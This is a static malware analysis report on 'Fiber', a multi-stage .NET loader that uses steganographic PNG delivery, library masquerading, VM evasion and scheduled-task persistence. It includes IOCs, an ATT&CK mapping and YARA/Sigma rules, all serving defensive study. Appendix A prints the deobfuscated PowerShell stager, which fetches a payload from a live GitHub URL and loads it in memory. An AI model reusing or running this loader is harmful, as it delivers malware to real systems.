# Malware Analysis Report -- "Fiber" Multi-Stage Steganographic .NET Loader & Task Scheduler Dropper (remcos RAT loader "OrderREFNo_115234118_05_2026.js")

| | |
|---|---|
| **Report title** | Fiber -- multi-stage steganographic .NET loader, dropper, and persistence component |
| **Analysis date** | 2026-06-08 |
| **Analyst** | Liakos Vasileios |
| **Status** | Static analysis complete; dynamic analysis and Stage-3 payload pending |
| **Sample family (working name)** | "Fiber" (after the non-standard `Fiber` namespace / entry class) |

---

## 1. Executive Summary

This report documents a multi-stage, fileless .NET malware chain combining steganographic delivery, identity masquerading, sandbox evasion, and Scheduled-Task persistence.

The chain begins with an obfuscated **PowerShell stager** that retrieves a PNG image from a decoy GitHub repository, carves a hidden payload from inside the image, deobfuscates it, and reflectively loads it into memory as a .NET assembly without ever writing it to disk. That assembly, analysed here as `download.exe` (`Fiber.Program`), is a **dropper/downloader and persistence installer** that masquerades as the legitimate open-source `Microsoft.Win32.TaskScheduler` library. On execution it decrypts a runtime configuration supplied as 19 task arguments, checks for virtual-machine/sandbox indicators and self-terminates if any are found, then abuses the Windows Task Scheduler COM API (the very library it impersonates) to register persistent tasks that re-launch a PowerShell payload on a timed interval and at every boot. It additionally carries an **encrypted embedded PE** (resource `aWmTo`), a further .NET assembly, that is decrypted and executed at runtime, indicating at least one more stage in the chain.

Confidence in the structural findings is **high** (derived from decompiled IL and recovered logic). The cleartext configuration (URLs, C2 endpoints, registry/file paths, task names) and the final-stage payload behaviour are **not yet recovered**, as they depend on the in-assembly string-decryption routine and the encrypted `aWmTo` resource; both require a string-table dump or dynamic analysis.

---

## 2. Artifact Inventory

| # | Artifact | Role | Type | Notes / Hash |
|---|----------|------|------|--------------|
| Stage 1 | PowerShell stager script (desguised in a .js file executed with wscript) | Steganographic in-memory loader | `.js` | SHA-256: B514C50E515FC5CB5F17625BE63284F1D0D8DD86C36EDC44B23C8E8BFD7EA3BA |
| -- | `*-jj9lrdnhr.png` | Steganographic carrier (hosted payload) | PNG / text-carved | URL recorded in §9; SHA-256: cfb4b83e10ef60e55ccb2b20d3330d2db00bb45eeca85765e45bb6b81bc355e2 |
| -- | Carved payload blob | Deobfuscated .NET assembly bytes | byte[] | Reverse + `#`->`A` + Base64; SHA-256: *(to be added)* |
| Stage 2 | `download.exe` | Dropper / downloader / persistence installer | .NET 4.5 PE32 (Console) | MVID `97821B39-E54C-39B7-84B4-BAC1B6ABE002`; SHA-256: 0043ff240c15d381348ce920a7de0ff1002e0635bead20c104cd758f43997b98 |
| -- | Embedded resource `aWmTo` | Encrypted Stage-3 PE | resource (~20,900 bytes) | Tibetan-script encoded header; SHA-256: bf404dc742d2cba04c7c70266f1e19af170207ee641f088a93fe2a339822be00 |
| Stage 3 | Decrypted `aWmTo` PE | Next-stage payload (unanalysed) | .NET PE (I386) | Pending decryption / dynamic |

---

## 3. Analysis Environment & Methodology

- **Approach:** static analysis only. Neither the stager nor the dropper was executed; the Stage-1 payload was carved and the Stage-2 assembly decompiled offline.
- **Stage 1 (PowerShell):** manual deobfuscation and variable renaming; payload carving via marker extraction; Python tooling used to Base64-decode and probe the 19-argument array (multiple XOR / keystream hypotheses tested -- none yielded cleartext, consistent with the in-assembly cipher confirmed in Stage 2).
- **Stage 2 (`download.exe`):** decompiled to C# with JetBrains dotPeek; IL/structure reviewed; embedded resource inspected via hex analysis.

---

## 4. Infection & Execution Chain

```
[Stage 1]  PowerShell stager
   │  GET https://raw.githubusercontent.com/<decoy-repo>/.../<timestamp>-jj9lrdnhr.png
   │  carve bytes between markers  IN-  ...  -in1
   │  deobfuscate:  '#' -> 'A'  ->  reverse  ->  Base64 decode
   │  AppDomain.CurrentDomain.Load(bytes)        # in-memory, no disk
   ▼
[Stage 2]  Fiber.Program.Main(a1 ... s1)   ==  download.exe
   │  1. decrypt all 19 args  (key = strtbl[23056], per-arg uF3EA.uF2D7)
   │  2. (flag h1)  register Scheduled Task -- variant 1   (VerificarMinutos)
   │  3. (flag n1)  register Scheduled Task -- variant 2   (VerificarMinutos)
   │  4. (flag b1)  conditional op  uF3ED(c1, d1, l1)
   │  5. (flag p1)  conditional op  uF3EE()
   │  6. (flag q1)  VM/sandbox check -> if detected: self-terminate
   │  7. payload exec/download  uF3F1(a1, f1, g1, e1)
   │       |_ decrypt + decompress embedded resource "aWmTo"
   ▼
[Stage 3]  Decrypted PE (.NET, I386)  -- loaded in memory  (unanalysed)
```

---

## 5. Stage 1 -- PowerShell Steganographic Loader

### 5.1 Behaviour
The stager builds a URL using a `'#'`->`'s'` substitution to hide the `https` / `githubusercontent` strings from casual inspection, downloads a PNG, and reads its bytes as a string.

### 5.2 Steganographic carving
The hidden payload is bracketed inside the image between the literal markers **`IN-`** (start) and **`-in1`** (end, located via `LastIndexOf`). The carved substring is deobfuscated by:
1. replacing `'#'` -> `'A'`,
2. reversing the character array,
3. joining and **Base64-decoding** into a `byte[]`.

### 5.3 Reflective handoff
The resulting bytes are loaded with `AppDomain.CurrentDomain.Load(...)` (fileless) and the loader invokes **`Fiber.Program.Main`** passing an array of 19 still-encrypted string arguments. This is the direct handoff to Stage 2.

**Evasions at this stage:** string-splitting to defeat keyword matching; abuse of a trusted host (`raw.githubusercontent.com`) and a benign-looking decoy repository name to evade proxy-log scrutiny; in-memory reflective load to avoid disk artifacts.

---

## 6. Stage 2 -- `download.exe` (`Fiber.Program`)

### 6.1 Identification & masquerade
The binary clones the metadata of the legitimate `dahall/TaskScheduler` NuGet package:

```
AssemblyCompany     : "GitHub Community"
AssemblyCopyright   : "Copyright (c) 2002-2025"
AssemblyProduct     : "Microsoft.Win32.TaskScheduler"
AssemblyTitle       : "Microsoft.Win32.TaskScheduler"
RepositoryUrl       : "https://github.com/dahall/taskscheduler"
AssemblyVersion     : 2.12.2.0
```

`[assembly: SuppressIldasm]` is set to hinder IL disassembly. The source tree embeds genuine decompiled library code (`Task.cs`, `Trigger.cs`, `TaskService.cs`, etc.) to blend the malicious logic among legitimate-looking files. Critically, the assembly is **unsigned** (`PublicKeyToken: null`), unlike the genuine package -- a reliable distinguisher.

### 6.2 Obfuscation techniques
- **Name obfuscation:** ~200+ classes/methods/fields renamed to Unicode Private Use Area characters (U+E000–U+F5FF), rendering most source filenames blank (`.cs`).
- **String encryption:** all string literals replaced with `uE0C1.uE000(index)` lookups into a runtime-decrypted table (indices observed up to ~32,202). Three init routines (`uE0C3.uE00F()`, `uE0CA.uE020()`, `uE0C7.uE01B()`) populate the table from the static module constructor `<Module>`.
- **Integer obfuscation:** constants wrapped in `uE0C2.uE006(n)`.
- **Embedded-resource encoding:** the `aWmTo` resource opens with UTF-8 Tibetan-script codepoints (U+0F00–U+0FFF), an encoding/cipher layer over the embedded PE.

### 6.3 Entry point & execution flow
`Fiber.Program.Main` is preserved via `[Obfuscation(Exclude=true, Feature="preserve-name")]` and takes **19 individual string parameters** (`a1`…`s1`) rather than `string[] args` -- the calling convention for a Scheduled-Task custom handler, confirming the malware is designed to be launched by Task Scheduler with pre-configured arguments. Reconstructed flow:

| Step | Condition | Action | Meaning |
|---|---|---|---|
| 1 | -- | `str = uE0C1.uE000(23056)`; each arg `= uF3EA.uF2D7(arg, str)` | Decrypt all 19 args with the recovered key string |
| 2 | `h1 == strtbl[23286]` | `uF3EB.uF2D7(m1,i1,j1,k1,l1,o1)` | Register Scheduled Task -- variant 1 |
| 3 | `n1 == strtbl[23286]` | `uF3EC.uF2D7(m1,i1,j1,k1,l1,o1)` | Register Scheduled Task -- variant 2 |
| 4 | `b1 == strtbl[23286]` | `uF3ED.uF2D7(c1,d1,l1)` | Conditional op (unattributed) |
| 5 | `p1 == strtbl[23286]` | `uF3EE.uF2D7()` | Conditional op (unattributed) |
| 6 | `!q1 OR VirtualMachineDetector.Assert()` | `uF3F0.uF2D7()` | Self-terminate if sandbox/VM detected |
| 7 | -- | `uF3F1.uF2D7(a1,f1,g1,e1)` | Download / execute payload |

The shared sentinel `strtbl[23286]` is the "enabled" flag value compared against `h1`, `n1`, `b1`, `p1`.

### 6.4 Argument map (19 parameters)
Inferred from how each decrypted argument is consumed:

| Param | Inferred role |
|---|---|
| `a1` | Payload locator (URL or data) for Step-7 download/exec |
| `b1` | Feature flag -> Step-4 op |
| `c1`, `d1` | Inputs to Step-4 op |
| `e1`, `f1`, `g1` | Inputs to Step-7 payload exec |
| `h1` | Flag -> enable persistence variant 1 |
| `i1` | Interpreter path (-> task action), e.g. `powershell.exe` |
| `j1` | Task action argument / label |
| `k1` | Working directory |
| `l1` | Shared parameter (persistence + Step-4) |
| `m1` | Interval in minutes (-> TimeTrigger) |
| `n1` | Flag -> enable persistence variant 2 |
| `o1` | Task name (attacker-controlled) |
| `p1` | Flag -> Step-5 op |
| `q1` | Flag -> enable VM/sandbox check |
| `r1`, `s1` | Unattributed (pending dynamic analysis) |

> Mapping is structural (from call sites). Cleartext values require the decrypted string table -- see §13.

### 6.5 VM / sandbox detection -- `VirtualMachineDetector`
`Assert()` runs up to **9 detection strategies** and returns the matched VM name if any fire:
1. **WMI `Win32_BIOS`** -- inspects `BiosCharacteristics` for hypervisor flags.
2. **WMI `Win32_ComputerSystem`** (WQL `strtbl[23177]`) -- manufacturer/model vs VM vendors (VMware, VirtualBox, QEMU, Hyper-V).
3. **WMI third class** (WQL `strtbl[30804]`) -- likely `Win32_BaseBoard`/`Win32_Processor`.
4. **Process enumeration** -- `Process.GetProcesses()` vs known VM process names (`vmtoolsd.exe`, `vboxservice.exe`, …).
5. **Service enumeration** -- `ServiceController.GetServices()` vs VM service identifiers.

Results for BIOS, ComputerSystem, the third class, services, processes, and a module/driver list are logged before returning. On any match, `Main` invokes the exit routine (Step 6).

### 6.6 Persistence -- `Microsoft.Win32.TaskScheduler.Class15.VerificarMinutos(...)`
*(The Portugese method name "CheckMinutes" is a language anomaly suggesting a non-English-speaking developer -- possible Brazilian origin. BRAZIU)*

Creates a Windows Scheduled Task:
- **Principal:** `LogonType = S4U` (value 6) -- runs silently without an interactive logon and without storing credentials.
- **Settings:** `RunOnlyIfLoggedOn = true` (overridden by S4U); `ExecutionTimeLimit` from parameter (default 1 day).
- **Action (`ExecAction`):** interpreter path from parameter; arguments built with the PowerShell template in §6.7; working directory from parameter.
- **Triggers:** `TimeTrigger` repeating every *N* minutes (parsed from the "minutes" parameter; **default 2 minutes** if invalid) **and** `BootTrigger` (fires at every startup).
- **Registration:** task name is attacker-controlled; registered into the root task folder.

Two variants are invoked (flags `h1`, `n1`), so up to two tasks with differing configs may be created.

### 6.7 PowerShell execution template
Internal constant in `ExecAction.cs`:
```
"-NoExit -Command \"& {{<# {0}:{1} #> {2}}}\""    // template
"powershell"                                       // interpreter
```
Resolved form:
```
powershell.exe -NoExit -Command "& {<# <label>:<id> #> <PAYLOAD>}"
```
The payload is hidden inside a PowerShell block comment (`<# … #>`) after the `&` call operator -- an evasion against command-line logging and naive script-block keyword filters. A `FromPowerShellCommand()` parser is also present, implying the malware can read back previously registered PowerShell task actions.

### 6.8 Embedded resource / Stage-3 payload -- `aWmTo`
- ~20,900 bytes, registered as an `<EmbeddedResource>`.
- **`0x000–0x1A3`:** encoded/encrypted header of UTF-8 Tibetan codepoints (likely custom XOR/substitution); first 4 bytes `30 00 74 9C` (candidate magic/key material).
- **`~0x1A4`+:** encrypted PE -- `MZ` (`4D 5A`) at ~`0x1A5` behind a non-standard prefix, `PE\0\0 L` 32-bit (I386); sections `.text`, `.reloc`. Contains `System.Resources.ResourceReader, mscorlib`, i.e. another **.NET assembly** -> multi-stage chain.
- Decompression via `System.IO.Compression` (GZip/Deflate) plus a custom decode is expected before `Assembly.Load()` / reflective load.

### 6.9 Suspicious imports & native API usage
| Reference | Likely malicious use |
|---|---|
| `Microsoft.VisualBasic` | `Interaction.Shell()` / filesystem ops |
| `System.IO.Compression` | Decompress embedded encrypted payload |
| `System.Management` | WMI VM/sandbox detection |
| `System.ServiceProcess` | Service enumeration (VM detection) |
| `System.Web.Extensions` | JSON (likely C2 comms) |
| `System.Runtime.InteropServices` | P/Invoke to native Win32 APIs |

`AllowUnsafeBlocks = true` enables pointer manipulation consistent with in-memory PE loading / injection. P/Invoke declarations sit inside the obfuscated unnamed `.cs` files and could not be fully resolved statically; candidate APIs include `VirtualAlloc(Ex)`, `WriteProcessMemory`, `CreateThread`/`CreateRemoteThread`, `NtUnmapViewOfSection`, `LoadLibrary`/`GetProcAddress`.

---

## 7. Configuration / 19-Argument Analysis

The 19 Base64 arguments observed in the Stage-1 loader are the parameters to `Fiber.Program.Main`. Earlier attempts to break them statically (repeating-key XOR, position-XOR, additive/subtractive, reversed-buffer XOR across key lengths 1–16) failed -- now explained: the decryption is **in-assembly**, using the key at string-table index `23056` via `uF3EA.uF2D7(arg, key)`. Recovering cleartext therefore requires the decrypted string table.

Structural observations recovered without the key (useful as IOC priors): a 195-byte main config blob; repeated argument pairs (suggesting reused values such as a domain or path); single-byte flags differing by one (the boolean `h1`/`n1`/`b1`/`p1`/`q1` toggles confirmed in Stage 2); trailing repeated bytes across arguments.

---

## 8. Capabilities Summary

- Fileless, in-memory delivery via steganography + reflective .NET load.
- Identity masquerade as a trusted signed library (unsigned in practice).
- Multi-layer obfuscation (PUA names, encrypted strings, encoded resource).
- Anti-analysis: 9-strategy VM/sandbox detection with self-termination.
- Persistence: S4U Scheduled Tasks with TimeTrigger + BootTrigger executing comment-hidden PowerShell.
- Staged payload delivery: embedded encrypted .NET PE plus a download/exec path (Step 7).
- Likely process injection / in-memory PE loading (unsafe code + P/Invoke).

---

## 9. Indicators of Compromise

**Network**
- `https://raw.githubusercontent.com/free-whiteboard-online/Free-Eraserio-Alternative-for-Collaborative-Design/0cfe073c81ad95001f8430b5ac3350bd657cb2bc/uploads/2026-05-18T07-30-14-563Z-jj9lrdnhr.png`
- Decoy repo pattern: `free-whiteboard-online/Free-Eraserio-Alternative-for-Collaborative-Design` (benign-software-themed lure on `raw.githubusercontent.com`).
- C2 / additional download URLs: **pending** (inside encrypted string table; recover via dynamic analysis).

**Host -- static**
- Assembly name `Microsoft.Win32.TaskScheduler`, version `2.12.2.0`, **MVID `97821B39-E54C-39B7-84B4-BAC1B6ABE002`**, `PublicKeyToken: null` (unsigned).
- Namespace `Fiber`; class `Class15`; method `VerificarMinutos`.
- Embedded resource name `aWmTo`; resource header magic `30 00 74 9C`.
- Steganography markers `IN-` … `-in1`.
- Stage-1 deobfuscation chain: `#`->`A`, reverse, Base64.
- Name_file.js `B514C50E515FC5CB5F17625BE63284F1D0D8DD86C36EDC44B23C8E8BFD7EA3BA`
- *-jj9lrdnhr.png  `cfb4b83e10ef60e55ccb2b20d3330d2db00bb45eeca85765e45bb6b81bc355e2`
- (Stage 2 Dropper / downloader / persistence installer)download.exe `0043ff240c15d381348ce920a7de0ff1002e0635bead20c104cd758f43997b98`

**Host -- behavioural**
- Scheduled Task(s): `S4U` logon, `TimeTrigger` (min ~2 min interval) + `BootTrigger`, action = `powershell.exe`.
- PowerShell command pattern:
  `powershell.exe -NoExit -Command "& {<# <label>:<id> #> <payload>}"`
- String-decrypt call shape: `uE0C1.uE000(<int index>)` (indices up to ~32,202).


---

## 10. MITRE ATT&CK Mapping

| Tactic | Technique | ID |
|---|---|---|
| Defense Evasion | Masquerading: Match Legitimate Name or Location | T1036.005 |
| Defense Evasion | Obfuscated Files or Information | T1027 |
| Defense Evasion | Indicator Removal: (SuppressIldasm) | T1027.002 |
| Defense Evasion | Command Obfuscation (PS comment block) | T1027.010 |
| Resource Development | Embedded / staged payloads | T1027.009 |
| Defense Evasion | Steganography | T1027.003 |
| Defense Evasion | Process Injection (likely) | T1055 |
| Discovery | Virtualization/Sandbox Evasion: System Checks (WMI) | T1497.001 |
| Discovery | Virtualization/Sandbox Evasion: Process/Service checks | T1497.001 |
| Persistence | Scheduled Task/Job: Scheduled Task | T1053.005 |
| Execution | Command and Scripting Interpreter: PowerShell | T1059.001 |
| Execution | Shared Modules / Reflective code loading | T1129 |
| Command and Control | Web service (GitHub) for staging | T1102 |
| Defense Evasion | Reflective Code Loading | T1620 |

---

## 11. Detection Opportunities

Sample rules for testing and tuning against the samples (???)

**YARA (static -- Stage 2)**
```yara
rule Fiber_TaskScheduler_Dropper
{
    meta:
        description = "Fiber multi-stage .NET dropper masquerading as Microsoft.Win32.TaskScheduler"
    strings:
        $ns       = "Fiber" ascii
        $res      = "aWmTo" ascii
        $verif    = "VerificarMinutos" ascii
        $mvid     = "97821B39-E54C-39B7-84B4-BAC1B6ABE002" ascii nocase
        $pstmpl   = "-NoExit -Command \"& {{<# {0}:{1} #> {2}}}\"" ascii
        $suppress = "SuppressIldasm" ascii
    condition:
        uint16(0) == 0x5A4D and 3 of them
}
```

**YARA (Stage-1 carrier / loader)**
```yara
rule Fiber_Stego_Loader_Markers
{
    meta:
        description = "PNG/text carrier with Fiber stager markers"
    strings:
        $start = "IN-" ascii
        $end   = "-in1" ascii
    condition:
        $start and $end
}
```

**Sigma (behavioural -- Scheduled Task persistence)**
```yaml
title: Suspicious Scheduled Task Running PowerShell with Comment-Hidden Command
logsource:
  product: windows
  service: security        # Event ID 4698 (task created); or Microsoft-Windows-TaskScheduler/Operational
detection:
  sel_task:
    EventID: 4698
  sel_ps:
    TaskContent|contains|all:
      - 'powershell'
      - '-NoExit'
      - '-Command'
      - '<#'
  condition: sel_task and sel_ps
level: high
```

**Hunting ideas**
- Scheduled tasks with **S4U** logon + **BootTrigger** + short repetition interval executing PowerShell.
- `powershell.exe` command lines containing `-NoExit -Command "& {<# ... #>`.
- Process/script reads from `raw.githubusercontent.com` to repos with software-lure names, followed by no on-disk write (in-memory load).
- Unsigned assemblies presenting `Microsoft.Win32.TaskScheduler` metadata (compare `PublicKeyToken` to the genuine package).
- QRadar: correlate proxy GET to `raw.githubusercontent.com` PNG -> `powershell.exe` spawning -> `schtasks`/Task Scheduler service task creation within a short window.

---

## 13. Limitations & Next Steps

**Limitations**
- Obfuscated class/method names (PUA) prevent full static resolution of the download/injection logic.
- All URLs, registry keys, file paths, and C2 addresses reside in the encrypted string table -- not recoverable statically.
- The `aWmTo` PE is encrypted; its algorithm and final-stage behaviour need a decryption pass or detonation.
- Steps 4 and 5 (flags `b1`, `p1`) and params `r1`/`s1` remain unattributed.

**Next steps**
1. Detonate Stage 2 in an isolated VM (defeat or satisfy the 9 VM checks) and dump the decrypted string table -> resolve all `uE0C1.uE000(index)` values, including the Step-1 key (`23056`) and the sentinel (`23286`).
2. Decode the `aWmTo` header (test XOR against the `30 00 74 9C` lead bytes / Tibetan layer), decompress, and carve the Stage-3 PE; analyse separately.
3. Decrypt the 19 arguments with the recovered routine/key -> produce the cleartext config (URLs, task names, intervals, paths) and fold into §9.
4. Resolve the P/Invoke set to confirm/deny process injection vs in-memory load.
5. Threat-intel correlation on `Fiber`, `aWmTo`, `VerificarMinutos`, the MVID, and the decoy-repo convention to map to a known family/campaign.
6. Validate the YARA/Sigma against the samples and tune.

---

## Appendix A -- Stage-1 Loader (Name_file.js) (deobfuscated, annotated, DO NOT EXECUTE)

```powershell
# --- annotated malware loader for analysis only ---

# 1. Build payload URL ('#' -> 's' deobfuscates https:// and githubusercontent)
$payloadUrl = 'http#://raw.githubu#ercontent.com/free-whiteboard-online/Free-Era#orio-Alternative-for-Collaborative-De#ign/0cfe073c81ad95001f8430b5ac3350bd657cb2bc/upload#/2026-05-18T07-30-14-563Z-jj9lrdnhr.png'.Replace('#','s')

# 2. Download the PNG bytes and read them as a string
$webClient        = New-Object Net.WebClient
$downloadedBytes  = $webClient.DownloadData($payloadUrl)
$payloadString    = [Text.Encoding]::UTF8.GetString($downloadedBytes)

# 3. Markers that bracket the hidden payload inside the image
$startMarker = 'IN-'
$endMarker   = '-in1'
$startIndex  = $payloadString.IndexOf($startMarker)
$endIndex    = $payloadString.LastIndexOf($endMarker)
if ($startIndex -eq -1 -or $endIndex -eq -1) { return }

# 4. Extract the text between the markers
$extractStart       = $startIndex + $startMarker.Length
$extractedSubstring = $payloadString.Substring($extractStart, $endIndex - $extractStart)

# 5. De-obfuscate: '#' -> 'A', reverse, join, Base64-decode
$charArray = $extractedSubstring.Replace('#','A').ToCharArray()
[Array]::Reverse($charArray)
$base64Payload          = $charArray -join ''
[byte[]]$assemblyBytes  = [Convert]::FromBase64String($base64Payload)

# 6. Reflectively load the .NET assembly in memory (==> download.exe / Fiber.Program)
$loadedAssembly = [AppDomain]::CurrentDomain.Load($assemblyBytes)

# 7. Invoke Fiber.Program.Main with 19 encrypted string arguments
#    (arguments decrypted inside the assembly via key = strtbl[23056])
```